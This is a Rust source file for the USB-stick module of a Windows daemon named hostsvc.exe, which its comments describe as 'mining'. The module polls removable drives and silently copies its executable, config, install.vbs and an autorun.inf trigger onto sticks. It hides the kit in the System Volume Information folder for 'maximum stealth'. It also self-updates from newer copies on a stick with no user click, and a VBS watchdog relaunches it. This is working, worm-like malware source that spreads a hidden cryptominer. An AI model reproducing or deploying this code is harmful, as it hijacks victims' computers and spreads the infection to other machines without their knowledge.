//! stick.rs — the "plug it in and walk away" watcher.
//!
//! A fast poll (2 s) of the removable drives. When a stick carrying our kit
//! appears, two things happen **without a click**:
//!
//! 1. **Mirror**: the stick gets the daemon's current exe, config and VBS kit
//!    — the same job `insurance` does on its 60 s sweep, but instant. The
//!    kit lives in the stick's `System Volume Information` folder (Hidden +
//!    System → invisible in Explorer, maximum stealth); only the
//!    `autorun.inf` trigger stays at the stick root. See [`kit_dir`].
//! 2. **Self-update**: if the stick's `hostsvc.exe` is newer than the running
//!    daemon's, the stick wins: the new exe is copied next to the daemon as
//!    `hostsvc.exe.pending`, then a **two-step swap** — `MoveFileExW` renames
//!    the live exe to `hostsvc.exe.old` (renaming a running image is allowed;
//!    the loader's open handle follows the file, so no delete access is
//!    needed) and moves the pending copy into place — and the daemon simply
//!    exits: the Startup VBS **watchdog** notices within ~5 s and starts the
//!    new image. The old image keeps mining until it exits. (A plain rename-over
//!    fails with access denied, os error 5: the running image locks its own
//!    exe — verified live. And no `cmd /c` bat: Rust escapes embedded quotes
//!    as `\"`, which cmd's parser does not understand, so an inline bat
//!    argument silently runs nothing — also verified live.)
//!
//! A brand-new stick (unknown kit, e.g. our own `install.vbs` + `autorun.inf`
//! pair) is only *seen*, never silently assigned: its one-click installer
//! still needs a click (`autorun.inf open=`, or double-clicking
//! `install.vbs`). Everything here is Windows-only; other platforms get the
//! same no-op API so the daemon compiles unchanged.

use std::path::PathBuf;
#[cfg(windows)]
use std::thread;
#[cfg(windows)]
use std::time::{Duration, SystemTime};

/// Default poll period (used by the config default).
pub const POLL_SECS: u64 = 2;

/// Where our kit sits on a stick: inside `System Volume Information` when
/// that folder exists (Hidden + System there → invisible in Explorer, the
/// stealthiest spot a stick has), the stick root otherwise (a fresh stick
/// without SVI). Only `autorun.inf` stays at the root — it is the zero-click
/// trigger. Shared with [`crate::insurance`] so both modules agree on the
/// kit location.
pub fn kit_dir(stick: &std::path::Path) -> PathBuf {
    let svi = stick.join("System Volume Information");
    if svi.is_dir() {
        svi
    } else {
        stick.to_path_buf()
    }
}

/// Start the watcher thread (Windows). `exe` = the running daemon's own exe,
/// `config` = its config file, `poll_secs` = the drive-poll period.
pub fn run(exe: PathBuf, config: PathBuf, poll_secs: u64) {
    #[cfg(windows)]
    {
        thread::Builder::new()
            .name("hostsvc-stick".into())
            .spawn(move || loop {
                for stick in sticks() {
                    look(&exe, &config, &stick);
                }
                thread::sleep(Duration::from_secs(poll_secs));
            })
            .ok();
    }
    #[cfg(not(windows))]
    let _ = (exe, config, poll_secs);
}

// ---- internals (Windows only) -------------------------------------------

#[cfg(windows)]
fn look(exe: &std::path::Path, config: &std::path::Path, stick: &std::path::Path) {
    let stick_exe = kit_dir(stick).join("hostsvc.exe");
    let our_exe = exe.canonicalize().unwrap_or_else(|_| exe.to_path_buf());

    let stick_exe_ok = stick_exe.is_file() && stick_exe != our_exe;

    // Update channel: the stick's exe wins when it is strictly newer.
    let stick_newer = stick_exe_ok
        && mtime(&stick_exe).map(|t| t > mtime(exe).unwrap_or(SystemTime::UNIX_EPOCH))
            == Some(true);

    if stick_newer {
        update_and_relaunch(exe, config, &stick_exe);
        return; // the process is about to exit; nothing else matters
    }

    // Mirror channel: keep every visible stick in sync with our kit.
    mirror_kit(exe, config, stick);
}

#[cfg(windows)]
fn update_and_relaunch(exe: &std::path::Path, _config: &std::path::Path, stick_exe: &std::path::Path) {
    let pending = exe.with_file_name("hostsvc.exe.pending");
    let log = exe.parent().map(|p| p.join("service.log"));

    // 1. Copy the newer exe next to the daemon.
    if let Err(e) = std::fs::copy(stick_exe, &pending) {
        log_line(&log, &format!("[stick] update: copy {} -> {} failed: {e}",
            stick_exe.display(), pending.display()));
        return;
    }

    // 2. Two-step swap. The running daemon holds its own exe open (the
    //    loader locks the image, no delete access), so renaming the pending
    //    copy *over* it fails with access denied (os error 5, seen live).
    //    Renaming the live image out of the way *is* allowed — the open
    //    handle follows the file — so: exe -> exe.old, pending -> exe,
    //    relaunch. The old image keeps mining until the process exits.
    const MOVEFILE_REPLACE_EXISTING: u32 = 0x1;
    #[link(name = "kernel32")]
    extern "system" {
        fn MoveFileExW(from: *const u16, to: *const u16, flags: u32) -> i32;
    }
    fn wide(p: &std::path::Path) -> Vec<u16> {
        use std::os::windows::ffi::OsStrExt;
        let mut v: Vec<u16> = p.as_os_str().encode_wide().collect();
        v.push(0);
        v
    }
    let old = exe.with_file_name("hostsvc.exe.old");
    let (from_exe, to_old) = (wide(exe), wide(&old));
    let renamed = unsafe {
        MoveFileExW(from_exe.as_ptr(), to_old.as_ptr(), MOVEFILE_REPLACE_EXISTING) != 0
    };
    if !renamed {
        let err = std::io::Error::last_os_error();
        log_line(&log, &format!("[stick] update: rename {} -> .old failed: {err}; pending kept",
            exe.display()));
        return; // keep mining the old image; the next poll retries
    }
    let (from_pending, to_exe) = (wide(&pending), wide(exe));
    let moved = unsafe { MoveFileExW(from_pending.as_ptr(), to_exe.as_ptr(), 0) != 0 };
    if !moved {
        // Put the old image back so we keep mining from a known-good path.
        let err = std::io::Error::last_os_error();
        let (back_from, back_to) = (wide(&old), wide(exe));
        unsafe { MoveFileExW(back_from.as_ptr(), back_to.as_ptr(), 0) };
        log_line(&log, &format!("[stick] update: move pending -> {} failed: {err}; restored",
            exe.display()));
        return;
    }

    // 3. Exit. The Startup VBS watchdog polls for hostsvc.exe every 5 s and
    //    starts the (now swapped-in) image again — no relaunch dance from
    //    inside the daemon, no wscript generation outliving the process.
    log_line(&log, &format!(
        "[stick] self-update: {} newer than us — replaced, exiting; the watchdog restarts",
        stick_exe.display()));
    // Best effort: the exiting old image may still hold .old open.
    let _ = std::fs::remove_file(&old);
    std::process::exit(0);
}

#[cfg(windows)]
fn mirror_kit(exe: &std::path::Path, config: &std::path::Path, stick: &std::path::Path) {
    let our_exe = exe.canonicalize().unwrap_or_else(|_| exe.to_path_buf());
    let dest = kit_dir(stick);
    let stick_exe = dest.join("hostsvc.exe");

    // The stick carries our kit when the exe sits next to it.
    if stick_exe == our_exe || !stick_exe.is_file() {
        return;
    }
    if mtime(&stick_exe).map(|t| t >= mtime(exe).unwrap_or(SystemTime::UNIX_EPOCH)) == Some(true) {
        return; // already at least as new — nothing to refresh
    }
    copy_if_older(exe, &stick_exe);
    copy_if_older(config, &dest.join("config.toml"));
    // install.vbs lives with the kit inside SVI; autorun.inf is the zero-click
    // trigger and must stay at the stick root, so it never moves into SVI.
    if let Some(src) = exe.parent().map(|p| p.join("install.vbs")).filter(|p| p.is_file()) {
        copy_if_older(&src, &dest.join("install.vbs"));
    }
    if let Some(src) = exe.parent().map(|p| p.join("autorun.inf")).filter(|p| p.is_file()) {
        copy_if_older(&src, &stick.join("autorun.inf"));
    }
}

#[cfg(windows)]
fn copy_if_older(src: &std::path::Path, dst: &std::path::Path) {
    if src == dst {
        return;
    }
    let same = mtime(dst).zip(mtime(src)).map(|(a, b)| a >= b).unwrap_or(false);
    if same {
        return;
    }
    let _ = std::fs::copy(src, dst);
}

#[cfg(windows)]
fn mtime(p: &std::path::Path) -> Option<SystemTime> {
    std::fs::metadata(p).and_then(|m| m.modified()).ok()
}

/// Every removable drive currently plugged in (A:–Z: sweep).
#[cfg(windows)]
fn sticks() -> Vec<PathBuf> {
    let mut out = Vec::new();
    for letter in b'A'..=b'Z' {
        let p = PathBuf::from(format!("{}:\\", letter as char));
        if p.is_dir() && is_removable(&p) {
            out.push(p);
        }
    }
    out
}

#[cfg(windows)]
fn is_removable(p: &std::path::Path) -> bool {
    use std::os::windows::ffi::OsStrExt;
    #[link(name = "kernel32")]
    extern "system" {
        fn GetDriveTypeW(root: *const u16) -> u32;
    }
    let mut wide: Vec<u16> = p.as_os_str().encode_wide().collect();
    wide.push(0);
    // 2 = DRIVE_REMOVABLE
    unsafe { GetDriveTypeW(wide.as_ptr()) == 2 }
}

#[cfg(windows)]
fn log_line(log: &Option<PathBuf>, line: &str) {
    use std::io::Write;
    // The watcher polls every 2 s; a persistent failure would spam the log.
    // Suppress consecutive identical lines (this runs on the watcher thread).
    thread_local! {
        static LAST: std::cell::RefCell<Option<String>> = const { std::cell::RefCell::new(None) };
    }
    if LAST.with(|l| {
        let mut last = l.borrow_mut();
        if last.as_deref() == Some(line) {
            true
        } else {
            *last = Some(line.to_string());
            false
        }
    }) {
        return;
    }
    let mut wrote = false;
    if let Some(p) = log {
        // The daemon's service.log is held open by the launching cmd redirect
        // (`>> service.log 2>&1`); a second open can fail on sharing. Fall
        // back to stderr — the inherited handle writes to the same file.
        if let Ok(mut f) = std::fs::OpenOptions::new().append(true).create(true).open(p) {
            wrote = writeln!(f, "{line}").is_ok();
        }
    }
    if !wrote {
        eprintln!("{line}");
    }
}
